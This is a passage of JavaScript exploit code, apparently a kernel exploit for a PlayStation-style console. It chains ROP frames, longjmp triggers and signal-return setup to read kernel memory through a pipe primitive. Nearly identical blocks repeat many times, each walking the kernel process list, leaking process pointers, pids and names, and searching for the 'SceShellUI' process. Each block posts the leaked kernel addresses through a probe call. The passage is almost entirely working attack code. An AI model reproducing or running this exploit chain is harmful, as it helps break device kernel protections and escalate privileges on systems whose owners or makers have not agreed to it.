p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-4', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-5', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-6', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-7', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-8', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-9', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-10', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-11', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-12', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-13', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-14', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-15', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-16', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-17', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-18', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
